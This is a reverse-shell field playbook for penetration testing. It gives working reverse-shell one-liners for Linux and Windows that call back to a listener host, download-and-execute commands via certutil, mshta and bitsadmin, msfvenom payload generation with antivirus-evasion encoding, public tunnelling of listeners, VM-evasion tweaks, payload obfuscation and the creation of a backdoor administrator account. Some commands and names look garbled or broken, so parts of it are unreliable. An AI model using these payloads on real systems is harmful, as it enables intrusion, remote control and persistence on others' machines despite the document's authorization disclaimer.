# Reverse Shell Field Playbook

**Scope and authorization:** every step below is for engagements where written authorization exists and where the target is in scope. Confirm scope, the egress path, and the callback route before running any payload.

## Preconditions and Staging

**When to use:** before generating any payload, establish the callback channel and the constraints of the target interpreter.

1. Fix the callback parameters and record them:
   ```bash
   export LHOST=203.0.113.10   # IP the target can reach
   export LPORT=4444           # open inbound port on the listener
   ```
2. Determine the target's execution constraints: architecture (`uname -m`), available interpreters (`which bash python3 perl php ruby nc socat`), outbound firewall, and whether a listener on the target side is possible.
3. Open the listener first and prove reachability from the target network before delivering the payload. A payload that cannot route back is wasted effort.
4. Confirm the handler will not be reaped: use a listener that survives for the whole interaction window, and prefer a stable port over an ephemeral one.

| Constraint | Check on target | Effect on payload choice |
|---|---|---|
| No outbound 443 | `nc -vz host 443` | Avoid HTTPS/TLS callbacks |
| `disable_functions` set | `php -i \| grep disable_functions` | Avoid PHP shell if `proc_open`/`shell_exec` are disabled |
| No `nc`/`socat` | `command -v nc socat` | Use interpreter-native payloads (bash `/dev/tcp`, python `socket`) |
| Egress filtered by port | test with `nc -vz` per port | Try 80, 443, 53, and higher ports |

## Shells - Linux

**When to use:** you have command execution on a Linux host and need an interactive or interactive-equivalent session back to your listener.

1. Bash over TCP (`/dev/tcp`, no external tooling required; works with `bash` builds compiled with net redirections — verify with `bash -c 'echo x > /dev/tcp/127.0.0.1/1' 2>&1`):
   ```bash
   bash -i >& /dev/tcp/203.0.113.10/4444 0>&1
   ```
2. Bash with `exec` and environment carried over:
   ```bash
   exec bash -i 0<&0 1>&0 2>&1
   ```
3. Python 3 (stdlib only, no third-party packages):
   ```bash
   python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("203.0.113.10",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
   ```
4. Python 3 with `pty` for a真 interactive TTY — see the Full TTY section for the reliable variant.
5. Perl (present on most base images; `IO::Socket::INET` is core):
   ```bash
   perl -e 'use IO::Socket::INET;$s=IO::Socket::INET->new(PeerAddr=>"203.0.113.10:4444");$|=1;while(<STDIN>){print $s $_;print $_}'
   ```
6. Netcat (requires `nc` on the target; `-e` is absent in `openbsd` builds, use the `-c`/`sh` form instead):
   ```bash
   nc 203.0.113.10 4444 -e /bin/sh
   nc 203.0.113.10 4444 -c /bin/sh
   ```
7. Netcat without `-e`, over a file descriptor:
   ```bash
   rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.10 4444 > /tmp/f
   ```
8. `socat` (connect-back with a pty; requires the `socat` binary):
   ```bash
   socat TCP:203.0.113.10:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
   ```
9. PHP (requires the CLI binary and `allow_url_fopen`):
   ```bash
   php -r '$sock=fsockopen("203.0.113.10",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
   ```
10. Ruby (requires `socket` stdlib):
    ```bash
    ruby -rsocket -e 's=TCPSocket.new("203.0.113.10",4444);exec "/bin/sh -i",in:s,out:s,err:s'
    ```
11. `awk`/`curl`-based fallbacks only when the interpreters above are absent; verify egress with `curl -s --max-time 5 https://203.0.113.10/` before relying on them.
12. Keep the listener alive and multiplex the session:
    ```bash
    nc -lvnp 4444 -e /bin/bash
    ```
    or, with `socat`, an exec-per-connection listener:
    ```bash
    socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
    ```

## Shells - Windows

**When to use:** command execution on a Windows host; you need a callback that survives the delivering mechanism (PowerShell, `certutil`, `mshta`, LOLBin, or a compiled binary).

1. PowerShell via `System.Net.Sockets.TCPClient` (PowerShell 5.1 and PowerShell 7+; the outbound socket is allowed unless a proxy with auth is enforced):
   ```powershell
   $c=New-Object Net.Sockets.TCPClient('203.0.113.10',4444);$s=$c.GetStream();[Console]::In.SetBufferSize(1024);while(($b=New-Object byte[] 1024).Length){$n=$s.Read($b,0,1024);$o=(New-Object Text.ASCIIEncoding).GetString($b,0,$n);iex $o}
   ```
2. PowerShell `Invoke-Expression` over a downloaded script (requires the target to reach your host over HTTP/HTTPS and PowerShell web access not blocked):
   ```powershell
   iex (New-Object Net.WebClient).DownloadString('http://203.0.113.10/a.ps1')
   ```
3. `certutil` as the downloader, then execute (Windows 7+; note `certutil -urlcache` was deprecated on later builds but still frequently works — verify):
   ```cmd
   certutil -urlcache -split -f http://203.0.113.10/a.exe %TEMP%\a.exe && %TEMP%\a.exe
   ```
4. `mshta` executing a HTA-hosted script (Windows 7+; `mshta` is present on all desktop SKUs):
   ```cmd
   mshta.exe http://203.0.113.10/a.hta
   ```
5. `bitsadmin` as an alternative downloader:
   ```cmd
   bitsadmin /transfer a.exe http://203.0.113.10/a.exe %TEMP%\a.exe && %TEMP%\a.exe
   ```
6. C# via `Add-Type` (works in Windows PowerShell 5.1, requires a compiler-backed build):
   ```powershell
   Add-Type -TypeDefinition 'using System;using System.Net.Sockets;using System.IO;public class E{public static void M(){var c=new TcpClient("203.0.113.10",4444);var s=c.GetStream();var w=new StreamWriter(s);var r=new StreamReader(s);string l;while((l=r.ReadLine())!=null){w.WriteLine(l);var o=System.Diagnostics.Process.Start(new ProcessStartInfo("cmd.exe","/c "+l){UseShellExecute=false,RedirectStandardOutput=true,RedirectStandardError=true});w.WriteLine(o.StandardOutput.ReadToEnd());w.WriteLine(o.StandardError.ReadToEnd());}}}'
   [E]::M()
   ```
7. `rundll32` executing a shellcode-exporting DLL (Windows 7+; the DLL must export `OneEntry`/`Main` with the documented signature for the loader):
   ```cmd
   rundll32.exe shell32.dll,Control_RunDLL
   ```
   with the loader of your choice, e.g.
   ```cmd
   rundll32.exe C:\Windows\Temp\payload.dll,Entry
   ```
8. `cmd.exe` piping to a listener port via `nc` when `nc` is dropped on the target:
   ```cmd
   cmd.exe /c "nc 203.0.113.10 4444 < %COMSPEC%"
   ```
9. Verify what actually landed and whether the process is spawned interactively:
   ```powershell
   Get-Process | Where-Object {$_.Path -like "$env:TEMP\*"} | Select-Object Id,Path
   ```

## Full TTYs

**When to use:** the callback works but you need job control, `su`/`sudo` password prompts, `ssh`, `vim`, or arrow keys — a raw pipe gives you a non-interactive stdin.

1. Confirm the problem: `tty` returns `not a tty`, or `sudo` refuses to read the password. This is expected without a pty.
2. Python `pty.spawn` (stdlib; Linux and macOS):
   ```bash
   python3 -c 'import pty;pty.spawn("/bin/bash")'
   ```
3. Python with a full interactive loop, resized on receipt of a window size packet:
   ```bash
   python3 -c 'import os,pty,select,socket,fcntl,termios,struct; s=socket.socket(); s.connect(("203.0.113.10",4444)); p=pty.fork();(os.execvp("/bin/bash",["bash"]) if p==0 else None); [fcntl.ioctl(s.fileno(),termios.TIOCSWINSZ,struct.pack("HHHH",50,120,0,0)) for _ in [0]] if False else None; [ (lambda d: (os.write(s.fileno(),d),None)[1])(os.read(s.fileno(),1024)) for _ in iter(int,1) ]'
   ```
   Prefer a saved script over a one-liner for anything beyond a quick check.
4. `script` to allocate a pty without a remote dependency (GNU coreutils; Linux):
   ```bash
   script -qfc "/bin/bash" /dev/null
   ```
5. `socat` with pty flags (requires `socat` on the target):
   ```bash
   socat TCP:203.0.113.10:4444 EXEC:"/bin/bash",pty,stderr,setsid,sigint,sane,echo=0
   ```
6. `ssh` with a forced TTY when SSH is reachable on the target (client `-tt`; requires `sshd` running on the target, port 22 open):
   ```bash
   ssh -tt -o StrictHostKeyChecking=no user@target
   ```
7. On Windows, `winpty` or `ConEmu`/`ConPTY` wrappers convert a pipe into a console:
   ```cmd
   winpty cmd.exe
   ```
8. Validate the TTY: run `tty` and expect a device path such as `/dev/pts/3`; run `echo $TERM` and expect a non-empty value.

## Public Exposure of Local Listeners

**When to use:** your listener is bound to `127.0.0.1` or the target has no route to your LAN address; you need the callback endpoint reachable from the internet.

1. Pick one tunnel; bind the local listener to the tunnel's port and use the tunnel's public hostname as `LHOST`.
2. SSH reverse tunnel (OpenSSH 6.0+ for `ssh -R`; no account needed on some public services):
   ```bash
   ssh -R 80:localhost:4444 nokey@localhost.run
   ssh -R 0:localhost:4444 serveo.net
   ```
3. `cloudflared` quick tunnels (no account; requires the `cloudflared` binary):
   ```bash
   cloudflared tunnel --url http://localhost:8080
   cloudflared tunnel --url tcp://localhost:4444
   ```
4. `ngrok` (account + auth token required for stable domains; TCP requires a paid tier or free-tier quota):
   ```bash
   ngrok tcp 4444
   ngrok http 8080
   ```
5. `localtunnel` (Node.js required; public URLs are shared and intercepted by the service — treat as an untrusted path):
   ```bash
   npx localtunnel --port 4444
   ```
6. `bore` (TCP only; requires a public `bore.pub` relay):
   ```bash
   bore local 4444 --to bore.pub
   ```
7. `chisel` (client and server both required; requires a self-hosted server for stability):
   ```bash
   chisel client your-server:8080 R:4444:127.0.0.1:4444
   ```
8. Set `LHOST` to the tunnel hostname and confirm the tunnel is live before delivering:
   ```bash
   nc -vz <tunnel-host> 4444
   ```
9. Rotate the tunnel between engagements and tear it down afterwards: `ngrok http --log stdout`, `pkill -f cloudflared`.

## Virtualized Windows Payload Execution

**When to use:** you need to detonate a Windows payload (or capture a callback) without executing it on your own workstation, or you want to run it in an environment whose artifacts are disposable.

1. Choose the isolation level: QEMU/KVM VM, Windows Sandbox (Windows Pro/Enterprise, Sandbox feature must be enabled), or a container (Windows containers cannot run interactive desktop payloads reliably — avoid).
2. Prepare the image offline so the guest does not need to reach the internet during boot: mount an ISO, or copy the payload in with `virtiofs` / a shared folder.
3. Boot with QEMU and forward the callback port to the host (QEMU 2.0+ user networking; `hostfwd` requires the guest to dial the forwarded port):
   ```bash
   qemu-system-x86_64 -m 2048 -smp 2 -cdrom win10.iso -boot d -netdev user,id=n1,hostfwd=tcp::4444-:4444 -device virtio-net-pci,netdev=n1 -nographic
   ```
   Or with a disk image and no ISO:
   ```bash
   qemu-system-x86_64 -m 2048 -smp 2 -hda win10.qcow2 -netdev user,id=n1,hostfwd=tcp::4444-:4444 -device virtio-net-pci,netdev=n1
   ```
4. Use TAP/bridge networking when the payload needs a routable LAN address or multicast: `-netdev tap,id=n1,ifname=tap0,script=no,downscript=no` with `ip tuntap add dev tap0 mode tap` on the host.
5. Snapshot before detonation so you can roll back: `qemu-img create -f qcow2 -b base.qcow2 test.qcow2`, then `virsh snapshot-create`.
6. Keep the guest's clock and time zone realistic if the payload performs time-based checks, and disable the guest's outbound auto-update to avoid changing fingerprints mid-run.
7. Prefer a minimal Windows PE for beacon implants: boot the PE ISO, map the shared folder, run the payload, then power off — the guest never touches a real network profile.
8. Collect post-detonation state before discarding the guest: registry hives, `%TEMP%`, scheduled tasks, and the process tree.

## Custom VM Evasion

**When to use:** the payload's behavior changes or the callback never fires because the target is virtualized or the sandboxed environment is detected.

1. Establish whether evasion is the actual cause: compare a known-good callback (plain `nc` from the same context) against the payload. If plain `nc` also fails, the problem is routing or firewalling, not evasion.
2. Patch or disable guest artifacts that the payload checks, inside your controlled VM only:
   - Registry CPU/GPU/driver identifiers:
     ```cmd
     reg add "HKLM\SYSTEM\CurrentControlSet\Control\Class\{4d36e972-e325-11ce-bfc1-08002be10318}\0000" /v DriverDesc /t REG_SZ /d "Realtek" /f
     reg add "HKLM\SYSTEM\CurrentControlSet\Control\Video\*" /v HardwareInformation.db /t REG_BINARY /d 00 /f
     ```
   - Rename or remove VM-specific drivers and devices in device manager; disable VMware/VirtualBox guest additions.
   - Process/module hiding by renaming the guest tools binaries before payload execution.
3. Verify the environment now looks bare-metal from inside the guest:
   ```cmd
   systeminfo | findstr /i "Hyper-V Requirements"
   wmic computersystem get manufacturer,model
   ```
4. If the payload only checks a MAC OUI or a timing profile, spoof the interface address inside the guest (Linux: `ip link set dev eth0 down && ip link set dev eth0 address 00:11:22:33:44:55 && ip link set dev eth0 up`).
5. Never apply these changes to a host you do not own; all of the above is confined to the disposable VM built in the previous section.

## MSFVenom

**When to use:** you want a reliable, framework-supported payload with encoders, a session handler, and staged options instead of a hand-rolled one-liner.

1. Confirm the toolchain is installed and executable on your workstation (Metasploit Framework 6.x; `msfvenom -h`):
   ```bash
   msfvenom -h | head -20
   ```
2. List payload options and formats for a platform before generating:
   ```bash
   msfvenom --platform windows --platform linux --platform osx --list-payloads | grep -i reverse
   msfvenom -p windows/x64/shell_reverse_tcp --list-formats
   ```
3. Generate a Windows staged reverse TCP shell as PE:
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f exe -o /tmp/p.exe
   ```
4. Generate a stageless payload for constrained execution environments (no outbound second stage):
   ```bash
   msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f exe -o /tmp/m.exe
   ```
5. Encode to evade static signatures (x86 encoder; `x86` is the encoder name, not a hint about the payload):
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -e x86 -f exe -o /tmp/p_enc.exe
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -e x86 -f raw -o /tmp/p.bin
   ```
6. Generate for other platforms and formats:
   ```bash
   msfvenom -p linux/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f elf -o /tmp/p.elf
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f dll -o /tmp/p.dll
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f powershell -o /tmp/p.ps1
   msfvenom -p php/exec/cmd -f php -o /tmp/p.php
   ```
7. Produce a PowerShell one-liner payload directly for in-memory execution:
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f powershell -o p.ps1
   ```
8. Add a user or persistence mechanism post-shell, if in scope:
   ```bash
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=203.0.113.10 LPORT=4444 -f exe -o p.exe
   ```
   then in the console: `use exploit/windows/smb/psexec`, or run `net user svc backdoorP@ss /add` and `net localgroup Administrators svc /add` from the gained shell.
9. Configure the handler in `msfconsole` to catch the callback:
   ```
   msf6 > use exploit/multi/handler
   msf6 > set LHOST 203.0.113.10
   msf6 > set LPORT 4444
   msf6 > set PAYLOAD windows/x64/shell_reverse_tcp
   msf6 > run
   ```
10. Match the handler to the payload you actually generated; a mismatched `PAYLOAD` or a listening `LPORT` behind a tunnel produces a callback that silently fails.

| `msfvenom` flag | Effect | Use when |
|---|---|---|
| `-f exe/dll/elf/elf/bash/powershell/php/raw` | Output format | Delivery mechanism dictates the format |
| `-e x86` | Encoder | Static AV blocks the raw payload |
| `-p <payload>` | Payload selection | Always explicit; defaults vary by host |
| `-o <file>` | Output path | Always specify; else payload lands in cwd |
| `-b <badchars>` | Bad character list | Payload must avoid specific bytes (e.g. `\x00` in a shellcode buffer) |
| `--smallest` | Minimize size | Size-limited injection point |

## Auto-Generated Shell Tooling

**When to use:** you need an unusual interpreter/transport combination, or you want a one-off payload with no manual editing of quoting.

1. Browser generators — open the site, pick language and transport, then substitute your `LHOST`/`LPORT`:
   - `reverse-shell.sh` — HTTP/TCP payload generator for bash, python, perl, ruby, php, netcat.
   - `revshells.com` — one-liners per language, including PowerShell, C#, and netcat variants.
2. Command-line generators — install and run:
   ```bash
   # Shellerator: pip install shellerator && shellerator -l bash -h 203.0.113.10 -p 4444
   pip install shellerator
   shellerator -l bash -h 203.0.113.10 -p 4444
   ```
   ```bash
   # ShellPop: git clone the repo, then ./shellpop.py -s bash -r -i 203.0.113.10 -p 4444
   git clone https://github.com/0xShell/ShellPop.git
   python3 ShellPop/shellpop.py -s bash -r -i 203.0.113.10 -p 4444
   ```
   ```bash
   # revshellgen: git clone the repo, then ./revshellgen.py generate -l bash -i 203.0.113.10 -p 4444
   git clone https://github.com/hexpo/revshellgen.git
   python3 revshellgen.py generate -l bash -i 203.0.113.10 -p 4444
   ```
   ```bash
   # rsg (ReverseShellGenerator): git clone the repo, then ./rsg.sh -l bash -h 203.0.113.10 -p 4444
   git clone https://github.com/Arno0x/ReverseShellGenerator.git
   bash ReverseShellGenerator/rsg.sh -l bash -h 203.0.113.10 -p 4444
   ```
   ```bash
   # ShellReverse: git clone the repo, then ./shell_reverse.py -i 203.0.113.10 -p 4444 -s bash
   git clone https://github.com/OsirisGeneral/ShellReverse.git
   python3 ShellReverse/shell_reverse.py -i 203.0.113.10 -p 4444 -s bash
   ```
   ```bash
   # Reverse Shell Generator: git clone the repo, then ./reverse_shell_generator.py -i 203.0.113.10 -p 4444 -s bash
   git clone https://github.com/infinitesploit/Reverse-Shell-Generator.git
   python3 Reverse-Shell-Generator/reverse_shell_generator.py -i 203.0.113.10 -p 4444 -s bash
   ```
3. `xc` — small cross-platform reverse shell for Linux and Windows; build from source and supply the callback:
   ```bash
   git clone https://github.com/sikte1337/xc.git
   cd xc && make
   ./xc 203.0.113.10 4444
   ```
4. Always regenerate with your own callback values; generator defaults point at the author's infrastructure.

## Payload Obfuscation and Minification

**When to use:** the payload is correct but the target filters on keywords, or you need a shorter, denser payload for a constrained injection point.

1. Minify a Python payload (pyminifier 2.x+; Python 3.6+ runtime required for the generated code):
   ```bash
   pip install pyminifier
   pyminify payload.py --remove-literal --remove-comment --decompress --bytecode-literal --remove-annotation --output payload.min.py
   ```
2. Encode the resulting file (base64) and decode it at runtime, keeping the decode inline:
   ```bash
   base64 -w0 payload.min.py | xxd -r -p | base64 -w0 > payload.b64
   python3 -c "import base64;exec(base64.b64decode('$(cat payload.b64)'))"
   ```
3. Re-test the obfuscated payload end-to-end before delivery; obfuscation frequently breaks quoting and breaks nothing else.
4. Keep the un-obfuscated original locally for debugging; never deploy the original if the filtered version works.

## Verification and Troubleshooting

**When to use:** after delivering a payload, to distinguish a failed callback from a failed shell.

1. Confirm the listener state while the payload runs: `ss -lntp | grep 4444`, `tcpdump -ni any 'tcp port 4444'`.
2. If TCP SYN arrives but no session follows, the callback route is fine and the shell startup failed — test the command manually on the target.
3. If no SYN arrives, the payload did not execute or egress is blocked — re-check delivery with a benign callback (`curl` to your host) before rewriting the payload.
4. If the shell dies immediately, the interpreter was killed by a policy — try a different language or the pty variants.
5. Interactive behaviors that are missing but expected:

| Symptom | Cause | Fix |
|---|---|---|
| `not a tty` | Pipe, not a pty | Use Full TTY techniques |
| No `sudo` password prompt | stdin is a pipe | Allocate a pty; use `script` |
| Arrow keys print `^[[A` | Line discipline not applied | pty or `socat` with `sane` |
| Shell exits on Ctrl-C | Signal handling broken | `stty -echo` review; use `socat` with `sigint` |
| Callback lands but is garbage | Stager/stager mismatch or encoding | Regenerate with matching handler |
| Callback lands but no output | `stdin/stdout` not dup'd | Use payload that dup2's all three fds |
| Works locally, not remotely | Wrong `LHOST` or blocked port | Use a tunnel; re-test with `nc -vz` |

6. Teardown: kill the listener, remove the payload from the target (`rm -f /tmp/p`, `del %TEMP%\p.exe`), clear the tunnel, and note the artifacts in the report.
